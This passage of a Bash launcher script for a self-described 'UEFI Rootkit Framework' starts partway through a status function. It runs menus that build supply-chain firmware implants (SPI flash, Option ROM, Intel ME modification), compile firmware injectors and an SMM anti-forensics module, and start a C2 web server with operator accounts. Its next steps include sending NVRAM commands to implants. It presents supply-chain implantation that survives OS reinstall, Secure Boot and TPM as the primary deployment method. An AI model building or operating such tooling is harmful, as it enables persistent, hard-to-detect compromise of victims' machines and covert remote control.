    echo -e "\n${CYAN}Stage 3: Firmware Tools${NC}"
    if [ -f "stage3_firmware_injection/flash_spi" ]; then
        echo -e "  ${GREEN}✓${NC} flash_spi ($(stat -c%s stage3_firmware_injection/flash_spi | numfmt --to=iec-i --suffix=B))"
    else
        echo -e "  ${RED}✗${NC} flash_spi not compiled"
    fi
    
    if [ -f "stage3_firmware_injection/fw_injector" ]; then
        echo -e "  ${GREEN}✓${NC} fw_injector ($(stat -c%s stage3_firmware_injection/fw_injector | numfmt --to=iec-i --suffix=B))"
    else
        echo -e "  ${RED}✗${NC} fw_injector not compiled"
    fi
    
    if [ -f "stage3_firmware_injection/fit_patcher" ]; then
        echo -e "  ${GREEN}✓${NC} fit_patcher ($(stat -c%s stage3_firmware_injection/fit_patcher | numfmt --to=iec-i --suffix=B))"
    else
        echo -e "  ${YELLOW}⚠${NC}  fit_patcher not compiled"
    fi
    
    echo -e "\n${CYAN}Advanced Tools${NC}"
    if [ -f "utils/gen_oprom.py" ]; then
        echo -e "  ${GREEN}✓${NC} gen_oprom.py (PCI Option ROM Generator)"
    else
        echo -e "  ${RED}✗${NC} gen_oprom.py not found"
    fi
    
    if [ -f "stage2_uefi_payload/edk2/ImplantSmm/smm_watchdog.c" ]; then
        echo -e "  ${GREEN}✓${NC} smm_watchdog.c (Anti-Forensics Monitor)"
    else
        echo -e "  ${RED}✗${NC} smm_watchdog.c not found"
    fi
    
    if [ -f "stage2_uefi_payload/edk2/ImplantDxe/PciOpromHooks.c" ]; then
        echo -e "  ${GREEN}✓${NC} PciOpromHooks.c (Option ROM Hooks)"
    else
        echo -e "  ${RED}✗${NC} PciOpromHooks.c not found"
    fi
    
    echo -e "\n${CYAN}QEMU Environment${NC}"
    if [ -f "qemu/OVMF_VARS.fd" ]; then
        echo -e "  ${GREEN}✓${NC} OVMF variables configured"
    else
        echo -e "  ${RED}✗${NC} Not setup (run QEMU setup)"
    fi
    
    if [ -f "qemu/test_disk.qcow2" ]; then
        echo -e "  ${GREEN}✓${NC} Virtual disk created"
    else
        echo -e "  ${RED}✗${NC} Virtual disk not created"
    fi
    
    echo -e "\n${CYAN}System Information${NC}"
    echo -e "  Kernel: $(uname -r)"
    echo -e "  Architecture: $(uname -m)"
    echo -e "  Distribution: $(lsb_release -d 2>/dev/null | cut -f2 || echo "Unknown")"
    
    echo -e "\n${BLUE}[*] Press Enter to continue...${NC}"
    read
}

supply_chain_menu() {
    print_stage_header "STAGE 0: SUPPLY CHAIN IMPLANTATION (PRIMARY)"
    
    echo -e "${RED}╔══════════════════════════════════════════════════════════════╗${NC}"
    echo -e "${RED}║          ⭐ PRIMARY DEPLOYMENT METHOD ⭐                      ║${NC}"
    echo -e "${RED}║                                                              ║${NC}"
    echo -e "${RED}║  Supply chain implantation is the HIGHEST PRIORITY          ║${NC}"
    echo -e "${RED}║  deployment vector. All other methods are fallbacks.        ║${NC}"
    echo -e "${RED}║                                                              ║${NC}"
    echo -e "${RED}║  Requires: Manufacturing/Logistics/Repair facility access   ║${NC}"
    echo -e "${RED}║  Detection: Hardware forensics only (SPI dump)              ║${NC}"
    echo -e "${RED}║  Persistence: Survives OS reinstall, Secure Boot, TPM       ║${NC}"
    echo -e "${RED}║                                                              ║${NC}"
    echo -e "${RED}╚══════════════════════════════════════════════════════════════╝${NC}"
    
    echo ""
    echo -e "${CYAN}Supply Chain Operations:${NC}"
    echo -e "  ${YELLOW}1${NC}) Build complete supply chain package (SPI + Option ROM)"
    echo -e "  ${YELLOW}2${NC}) Analyze Intel ME firmware"
    echo -e "  ${YELLOW}3${NC}) View deployment priority documentation"
    echo -e "  ${BLUE}0${NC}) Return to main menu"
    echo ""
    echo -n "Select option: "
    read -r sc_choice
    
    case $sc_choice in
        1)
            cd "${SCRIPT_DIR}/stage0_supply_chain/firmware_builder"
            ./build_supply_chain_firmware.sh
            cd "$SCRIPT_DIR"
            ;;
        2)
            echo -e "\n${CYAN}Intel ME Firmware Analyzer${NC}"
            echo -n "ME firmware file (or Enter to skip): "
            read -r me_file
            
            if [ -n "$me_file" ] && [ -f "$me_file" ]; then
                python3 "${SCRIPT_DIR}/stage0_supply_chain/me_implant/me_modifier.py" --analyze "$me_file"
            else
                echo -e "${BLUE}[*] Showing ME modifier help:${NC}"
                python3 "${SCRIPT_DIR}/stage0_supply_chain/me_implant/me_modifier.py" --help
            fi
            
            echo -e "\n${BLUE}[*] Press Enter to continue...${NC}"
            read
            ;;
        3)
            if command -v less &> /dev/null; then
                less "${SCRIPT_DIR}/stage0_supply_chain/DEPLOYMENT_PRIORITY.md"
            else
                cat "${SCRIPT_DIR}/stage0_supply_chain/DEPLOYMENT_PRIORITY.md"
                echo -e "\n${BLUE}[*] Press Enter to continue...${NC}"
                read
            fi
            ;;
        0)
            return
            ;;
    esac
}

main_menu() {
    while true; do
        print_banner
        
        echo -e "${YELLOW}╔══════════════════════════════════════════════════════════════╗${NC}"
        echo -e "${YELLOW}║  Deployment Priority: Stage 0 (Supply Chain) is PRIMARY     ║${NC}"
        echo -e "${YELLOW}║  All other stages are FALLBACK methods                      ║${NC}"
        echo -e "${YELLOW}╚══════════════════════════════════════════════════════════════╝${NC}"
        echo ""
        
        echo -e "${CYAN}Main Menu:${NC}"
        echo -e "  ${YELLOW}⭐ 1${NC}) ${YELLOW}STAGE 0: Supply chain implantation (PRIMARY)${NC}"
        echo -e "  ${BLUE}2${NC}) Check dependencies"
        echo -e "  ${BLUE}3${NC}) Compile all components"
        echo -e "  ${BLUE}4${NC}) Show project status"
        echo -e "  ${GREEN}5${NC}) Run QEMU testing (SAFE)"
        echo -e "  ${RED}6${NC}) Run hardware testing (DANGEROUS)"
        echo -e "  ${BLUE}7${NC}) Advanced offensive tools"
        echo -e "  ${BLUE}8${NC}) Open documentation"
        echo -e "  ${BLUE}0${NC}) Exit"
        echo ""
        echo -n "Select option: "
        read -r choice
        
        case $choice in
            1)
                supply_chain_menu
                ;;
            2)
                check_dependencies
                echo -e "\n${BLUE}[*] Press Enter to continue...${NC}"
                read
                ;;
            3)
                compile_all
                ;;
            4)
                show_status
                ;;
            5)
                run_qemu_test
                ;;
            6)
                run_hardware_test
                ;;
            7)
                advanced_tools_menu
                ;;
            8)
                echo -e "\n${CYAN}Available Documentation:${NC}"
                echo -e "  ${BLUE}1${NC}) PROJECT.md - Project overview and system effects"
                echo -e "  ${BLUE}2${NC}) DETECTION_AND_MITIGATION.md - Security analysis"
                echo -e "  ${BLUE}3${NC}) qemu/README.md - QEMU testing guide"
                echo -e "  ${YELLOW}4${NC}) stage0_supply_chain/DEPLOYMENT_PRIORITY.md - Supply chain priority"
                echo -e "  ${BLUE}0${NC}) Back"
                echo ""
                echo -n "Select document: "
                read -r doc_choice
                
                case $doc_choice in
                    1) less PROJECT.md ;;
                    2) less DETECTION_AND_MITIGATION.md ;;
                    3) less qemu/README.md ;;
                    4) less stage0_supply_chain/DEPLOYMENT_PRIORITY.md ;;
                esac
                ;;
            0)
                echo -e "\n${GREEN}[+] Exiting${NC}\n"
                exit 0
                ;;
            *)
                echo -e "${RED}[!] Invalid option${NC}"
                sleep 1
                ;;
        esac
    done
}

# Main execution
if [ "$1" = "--help" ] || [ "$1" = "-h" ]; then
    echo "UEFI Rootkit Framework - Master Launcher"
    echo ""
    echo "Usage: $0 [command]"
    echo ""
    echo "Commands:"
    echo "  web          - Start C2 web interface on localhost:8040 (Docker/Podman)"
    echo "  web-dev      - Start C2 web interface in dev mode (No containers)"
    echo "  web-stop     - Stop web-dev services"
    echo "  supply-chain - Supply chain implantation builder (PRIMARY)"
    echo "  c2           - C2 server management (Phase 11)"
    echo "  compile      - Compile all components"
    echo "  check-deps   - Check dependencies"
    echo "  status       - Show project status"
    echo "  qemu         - Launch QEMU testing environment"
    echo "  hardware     - Access hardware testing (dangerous)"
    echo "  advanced     - Advanced offensive tools menu"
    echo "  validate     - Run Tier-0 validation framework"
    echo "  menu         - Interactive menu
  (no args)    - Auto-build all components"
    echo ""
    echo "Deployment Priority:"
    echo "  1. Supply chain (Stage 0) - PRIMARY method"
    echo "  2. OS infection (Stage 1) - Fallback"
    echo "  3. ESP hijack (Stage 2)   - Fallback"
    echo ""
    echo "Phase 11 - C2 Infrastructure:"
    echo "  - Flask backend + React dashboard"
    echo "  - Bridge agents (uefi_beacond, wmi_collector)"
    echo "  - NVRAM C2 client (12 commands)"
    echo "  - Docker deployment"
    echo ""
    exit 0
fi

if [ "$1" = "supply-chain" ]; then
    supply_chain_menu
    exit 0
elif [ "$1" = "c2" ]; then
    c2_server_menu
    exit 0
elif [ "$1" = "compile" ]; then
    compile_all
    exit 0
elif [ "$1" = "check-deps" ]; then
    check_dependencies
    exit 0
elif [ "$1" = "status" ]; then
    show_status
    exit 0
elif [ "$1" = "qemu" ]; then
    run_qemu_test
    exit 0
elif [ "$1" = "hardware" ]; then
    run_hardware_test
    exit 0
elif [ "$1" = "advanced" ]; then
    advanced_tools_menu
    exit 0
elif [ "$1" = "validate" ]; then
    if [ -f "${SCRIPT_DIR}/utils/tier0_validator.sh" ]; then
        sudo bash "${SCRIPT_DIR}/utils/tier0_validator.sh"
    else
        echo -e "${RED}[!] tier0_validator.sh not found${NC}"
    fi
    exit 0
elif [ "$1" = "web-dev" ]; then
    print_banner
    echo -e "\n${CYAN}[*] Starting C2 Web Infrastructure (Dev Mode) on localhost:8040${NC}\n"
    
    cd "${SCRIPT_DIR}/c2_server"
    
    # Check dependencies
    if ! command -v python3 &> /dev/null; then
        echo -e "${RED}[!] Python3 not installed${NC}"
        exit 1
    fi
    
    if ! command -v npm &> /dev/null; then
        echo -e "${RED}[!] npm not installed${NC}"
        echo -e "${YELLOW}[*] Install with: sudo apt install nodejs npm${NC}"
        exit 1
    fi
    
    # Generate certificates if not exist
    if [ ! -f "backend/certs/server.crt" ]; then
        echo -e "${BLUE}[*] Generating TLS certificates...${NC}"
        mkdir -p backend/certs
        openssl req -x509 -newkey rsa:4096 -nodes \
            -keyout backend/certs/server.key \
            -out backend/certs/server.crt \
            -days 365 \
            -subj "/C=US/ST=State/L=City/O=C2/CN=localhost" 2>/dev/null
        chmod 600 backend/certs/server.key
    fi
    
    # Install Python dependencies
    echo -e "${BLUE}[*] Checking Python dependencies...${NC}"
    if [ ! -d "backend/venv" ]; then
        echo -e "${BLUE}[*] Creating Python virtual environment...${NC}"
        cd backend
        python3 -m venv venv
        source venv/bin/activate
        pip install -r requirements.txt
        cd ..
    else
        cd backend
        source venv/bin/activate
        cd ..
    fi
    
    # Install Node dependencies
    echo -e "${BLUE}[*] Checking Node dependencies...${NC}"
    if [ ! -d "frontend/node_modules" ]; then
        echo -e "${BLUE}[*] Installing Node dependencies...${NC}"
        cd frontend
        npm install
        cd ..
    fi
    
    # Initialize database
    echo -e "${BLUE}[*] Initializing database...${NC}"
    cd backend
    if [ ! -f "c2_server.db" ]; then
        source venv/bin/activate
        FLASK_APP=app.py python3 -m flask init-db
        deactivate
    fi
    cd ..
    
    echo -e "\n${GREEN}[+] Starting Backend on https://localhost:5000${NC}"
    echo -e "${GREEN}[+] Starting Frontend on https://localhost:8040${NC}\n"
    
    # Start backend in background
    cd backend
    bash -c "source venv/bin/activate && FLASK_APP=app.py python3 -m flask run --host=0.0.0.0 --port=5000 --cert=certs/server.crt --key=certs/server.key" > ../backend.log 2>&1 &
    BACKEND_PID=$!
    echo $BACKEND_PID > ../backend.pid
    cd ..
    
    sleep 3
    
    # Start frontend
    cd frontend
    npm run dev 2>&1 | tee ../frontend.log &
    FRONTEND_PID=$!
    echo $FRONTEND_PID > ../frontend.pid
    cd ..
    
    echo -e "\n${GREEN}[+] Services Started${NC}"
    echo -e "${CYAN}[*] Backend PID: $BACKEND_PID (log: c2_server/backend.log)${NC}"
    echo -e "${CYAN}[*] Frontend PID: $FRONTEND_PID (log: c2_server/frontend.log)${NC}"
    echo -e "${CYAN}[*] Dashboard: https://localhost:8040${NC}"
    echo -e "\n${YELLOW}[*] Create operator: ./c2_server/create-operator.sh${NC}"
    echo -e "${YELLOW}[*] Stop services: ./run.sh web-stop${NC}\n"
    
    # Open browser
    sleep 2
    if command -v xdg-open &> /dev/null; then
        xdg-open https://localhost:8040 2>/dev/null &
    elif command -v firefox &> /dev/null; then
        firefox https://localhost:8040 2>/dev/null &
    fi
    
    # Wait for user interrupt
    echo -e "${BLUE}[*] Press Ctrl+C to stop services...${NC}\n"
    trap "kill $BACKEND_PID $FRONTEND_PID 2>/dev/null; echo -e '\n${GREEN}Services stopped${NC}'; exit 0" INT TERM
    wait
    
    cd "${SCRIPT_DIR}"
    exit 0
elif [ "$1" = "web-stop" ]; then
    echo -e "${CYAN}[*] Stopping C2 Web Services${NC}"
    
    if [ -f "${SCRIPT_DIR}/c2_server/backend.pid" ]; then
        BACKEND_PID=$(cat "${SCRIPT_DIR}/c2_server/backend.pid")
        kill $BACKEND_PID 2>/dev/null && echo -e "${GREEN}[+] Backend stopped (PID: $BACKEND_PID)${NC}" || echo -e "${YELLOW}[*] Backend not running${NC}"
        rm "${SCRIPT_DIR}/c2_server/backend.pid"
    fi
    
    if [ -f "${SCRIPT_DIR}/c2_server/frontend.pid" ]; then
        FRONTEND_PID=$(cat "${SCRIPT_DIR}/c2_server/frontend.pid")
        kill $FRONTEND_PID 2>/dev/null && echo -e "${GREEN}[+] Frontend stopped (PID: $FRONTEND_PID)${NC}" || echo -e "${YELLOW}[*] Frontend not running${NC}"
        rm "${SCRIPT_DIR}/c2_server/frontend.pid"
    fi
    
    if [ ! -f "${SCRIPT_DIR}/c2_server/backend.pid" ] && [ ! -f "${SCRIPT_DIR}/c2_server/frontend.pid" ]; then
        echo -e "${YELLOW}[*] No services running${NC}"
    fi
    
    exit 0
elif [ "$1" = "web" ]; then
    print_banner
    echo -e "\n${CYAN}[*] Starting C2 Web Infrastructure on localhost:8040${NC}\n"
    
    cd "${SCRIPT_DIR}/c2_server"
    
    # Check for container runtime (docker or podman)
    CONTAINER_CMD=""
    COMPOSE_CMD=""
    
    if command -v podman &> /dev/null; then
        CONTAINER_CMD="podman"
        if command -v podman-compose &> /dev/null; then
            COMPOSE_CMD="podman-compose"
        else
            COMPOSE_CMD="podman compose"
        fi
        echo -e "${BLUE}[*] Using Podman container runtime${NC}"
    elif command -v docker &> /dev/null; then
        CONTAINER_CMD="docker"
        COMPOSE_CMD="docker-compose"
        echo -e "${BLUE}[*] Using Docker container runtime${NC}"
    else
        echo -e "${RED}[!] No container runtime found (docker or podman)${NC}"
        echo -e "${YELLOW}[*] Install with: sudo apt install podman podman-compose${NC}"
        exit 1
    fi
    
    # Generate certificates if not exist
    if [ ! -f "backend/certs/server.crt" ]; then
        echo -e "${BLUE}[*] Generating TLS certificates...${NC}"
        mkdir -p backend/certs
        openssl req -x509 -newkey rsa:4096 -nodes \
            -keyout backend/certs/server.key \
            -out backend/certs/server.crt \
            -days 365 \
            -subj "/C=US/ST=State/L=City/O=C2/CN=localhost" 2>/dev/null
        chmod 600 backend/certs/server.key
    fi
    
    # Generate environment variables if not exist
    if [ ! -f ".env" ]; then
        echo -e "${BLUE}[*] Generating environment variables...${NC}"
        cat > .env <<EOF
C2_SECRET_KEY=$(openssl rand -hex 32)
JWT_SECRET_KEY=$(openssl rand -hex 32)
C2_MASTER_KEY=$(openssl rand -hex 32)
EOF
        chmod 600 .env
    fi
    
    # Start containers
    echo -e "${BLUE}[*] Starting containers...${NC}"
    $COMPOSE_CMD up -d
    
    # Wait for services to start
    echo -e "${BLUE}[*] Waiting for services to start...${NC}"
    sleep 5
    
    # Check if database is initialized
    if ! $CONTAINER_CMD exec c2_backend flask db-status &>/dev/null; then
        echo -e "${BLUE}[*] Initializing database...${NC}"
        $CONTAINER_CMD exec c2_backend flask init-db
    fi
    
    # Check if operator exists
    if ! $CONTAINER_CMD exec c2_backend flask operator-exists &>/dev/null; then
        echo -e "\n${CYAN}[*] No operator account found. Creating one...${NC}\n"
        $CONTAINER_CMD exec -it c2_backend flask create-operator
    fi
    
    echo -e "\n${GREEN}[+] C2 Web Interface Started Successfully${NC}"
    echo -e "${CYAN}[*] URL: https://localhost:8040${NC}\n"
    
    # Open browser
    if command -v xdg-open &> /dev/null; then
        xdg-open https://localhost:8040 2>/dev/null &
    elif command -v firefox &> /dev/null; then
        firefox https://localhost:8040 2>/dev/null &
    elif command -v chromium &> /dev/null; then
        chromium https://localhost:8040 2>/dev/null &
    fi
    
    echo -e "${YELLOW}[*] View logs with: cd c2_server && $COMPOSE_CMD logs -f${NC}"
    echo -e "${YELLOW}[*] Stop with: cd c2_server && $COMPOSE_CMD down${NC}\n"
    
    cd "${SCRIPT_DIR}"
    exit 0
elif [ "$1" = "menu" ]; then
    main_menu
else
    # Auto-build mode when no arguments provided
    print_banner
    
    echo -e "${YELLOW}╔══════════════════════════════════════════════════════════════╗${NC}"
    echo -e "${YELLOW}║         AUTO-BUILD MODE: Building All Components            ║${NC}"
    echo -e "${YELLOW}║   (Use './run.sh menu' for interactive mode)                ║${NC}"
    echo -e "${YELLOW}╚══════════════════════════════════════════════════════════════╝${NC}\n"
    
    # Check dependencies first
    check_dependencies || {
        echo -e "\n${RED}[!] Dependency check failed. Install missing components and try again.${NC}\n"
        exit 1
    }
    
    # Compile all components
    echo -e "\n${CYAN}[*] Starting automatic compilation of all components...${NC}\n"
    sleep 2
    
    compile_stage1 || echo -e "${YELLOW}[!] Stage 1 compilation had issues (continuing...)${NC}"
    compile_stage3 || echo -e "${YELLOW}[!] Stage 3 compilation had issues (continuing...)${NC}"
    compile_stage2 || echo -e "${YELLOW}[!] Stage 2 compilation had issues (continuing...)${NC}"
    
    echo -e "\n${GREEN}╔══════════════════════════════════════════════════════════════╗${NC}"
    echo -e "${GREEN}║              AUTO-BUILD COMPLETE                             ║${NC}"
    echo -e "${GREEN}╚══════════════════════════════════════════════════════════════╝${NC}\n"
    
    # Show final status
    show_status
    
    echo -e "\n${CYAN}[*] Next steps:${NC}"
    echo -e "  ${YELLOW}1${NC}) Build supply chain package: ${BLUE}./run.sh supply-chain${NC}"
    echo -e "  ${YELLOW}2${NC}) Deploy C2 infrastructure:  ${BLUE}./run.sh c2${NC}"
    echo -e "  ${YELLOW}3${NC}) Run QEMU testing:          ${BLUE}./run.sh qemu${NC}"
    echo -e "  ${YELLOW}4${NC}) Validate deployment:       ${BLUE}./run.sh validate${NC}"
    echo -e "  ${YELLOW}5${NC}) Send NVRAM commands:       ${BLUE}sudo ./utils/nvram_c2_client <command>${NC}\n"
fi
